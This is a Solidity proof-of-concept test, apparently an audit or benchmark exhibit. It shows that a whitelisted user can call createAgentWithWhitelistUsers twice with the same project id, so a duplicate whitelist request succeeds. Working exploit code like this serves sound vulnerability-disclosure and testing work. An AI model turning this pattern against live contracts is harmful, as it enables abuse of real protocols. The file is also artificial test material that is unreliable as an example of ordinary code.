// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xBEEF);
        MockERC721 nft = new MockERC721();

        blueprint.setNFTContractAddress(address(nft));
        nft.mint(user, 1);
        blueprint.addWhitelistAddress(user);

        _victim(user);
        _attacker(user);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("duplicate-whitelist-project");
        string memory prop = "base64Proposal";

        vm.startPrank(user);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(pid, prop, address(0), "url1", 1);

        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
                pid,
                prop,
                address(0),
                "url2",
                1
            )
        );
        vm.stopPrank();

        assertTrue(ok, "second duplicate whitelist request did not succeed");
        assertTrue(req1 != bytes32(0), "first request was not created");
    }
}
